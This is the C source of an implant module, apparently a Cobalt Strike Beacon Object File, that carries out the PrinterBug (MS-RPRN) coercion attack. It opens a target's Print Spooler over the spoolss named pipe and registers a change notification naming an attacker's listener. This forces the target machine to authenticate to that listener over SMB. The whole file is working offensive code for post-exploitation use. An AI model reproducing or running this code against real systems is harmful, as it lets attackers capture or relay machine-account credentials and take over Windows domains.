/*
 * bof-printerbug <target> <listener>
 *
 * MS-RPRN coercion: open the target's print server and ask it for a change
 * notification whose "local machine" is the listener.  The spooler then
 * connects back to \\listener over SMB (or RPC-over-TCP on newer builds).
 *
 * This is the classic PrinterBug / SpoolSample primitive.  It requires the
 * Print Spooler to be running on the target; no admin rights are needed on
 * most hosts.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"

void go(char *args, int alen)
{
    datap parser;
    char *target, *listener;
    int tlen = 0, llen = 0;
    wchar_t wtarget[256], wlistener[256];
    RPC_CSTR binding = NULL;
    RPC_BINDING_HANDLE bh = NULL;
    handle_t hPrinter = NULL;
    DWORD rc;

    BeaconDataParse(&parser, args, alen);
    target   = BeaconDataExtract(&parser, &tlen);
    listener = BeaconDataExtract(&parser, &llen);
    if (!target || !target[0] || !listener || !listener[0]) {
        BeaconPrintf(CALLBACK_ERROR,
                     "usage: printerbug <target> <listener>\n");
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "================ PrinterBug / MS-RPRN ================\n");
    BeaconPrintf(CALLBACK_OUTPUT, "[*] target   : %s\n", target);
    BeaconPrintf(CALLBACK_OUTPUT, "[*] listener : \\\\%s\n", listener);

    {
        char s[512];
        bof_strncpy(s, "\\\\", sizeof(s));
        bof_strncat(s, target, sizeof(s) - bof_strlen(s) - 1);
        bof_a2w(s, wtarget, 256);
    }
    {
        char s[512];
        bof_strncpy(s, "\\\\", sizeof(s));
        bof_strncat(s, listener, sizeof(s) - bof_strlen(s) - 1);
        bof_a2w(s, wlistener, 256);
    }

    rc = RPCRT4$RpcStringBindingComposeA(NULL, (RPC_CSTR)"ncacn_np",
            (RPC_CSTR)target, (RPC_CSTR)"\\pipe\\spoolss", NULL, &binding);
    if (rc != RPC_S_OK) {
        bof_error_rpc("RpcStringBindingCompose(ncacn_np)", rc,
                      "cannot build the spoolss binding");
        bof_error_context("target", target);
        return;
    }
    rc = RPCRT4$RpcBindingFromStringBindingA(binding, &bh);
    RPCRT4$RpcStringFreeA(&binding);
    if (rc != RPC_S_OK || !bh) {
        bof_error_rpc("RpcBindingFromStringBinding(spoolss)", rc,
                      "SMB/RPC to the target failed; check port 445 and credentials");
        return;
    }

    rc = SPOOLSS$RpcOpenPrinter(wtarget, &hPrinter, NULL, NULL, 0);
    if (rc != 0 || !hPrinter) {
        bof_error_rpc("RpcOpenPrinter", rc,
                      "the target spooler is unavailable or access was denied");
        RPCRT4$RpcBindingFree(&bh);
        return;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[+] opened the target print server\n");

    /*
     * pszLocalMachine is the machine the spooler will contact through
     * RpcReplyOpenPrinter; pOptions must be NULL for the coercion.
     */
    rc = SPOOLSS$RpcRemoteFindFirstPrinterChangeNotificationEx(
            hPrinter, 0x00000100 /* PRINTER_CHANGE_ADD_JOB */, 0,
            wlistener, 0, NULL);
    if (rc == 0)
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[+] change notification accepted\n");
    else
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] RpcRemoteFindFirstPrinterChangeNotificationEx "
                     "returned 0x%08lx\n", (unsigned long)rc);

    SPOOLSS$RpcClosePrinter(&hPrinter);
    RPCRT4$RpcBindingFree(&bh);
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] watch the listener for an SMB/RPC authentication from %s\n",
                 target);
}
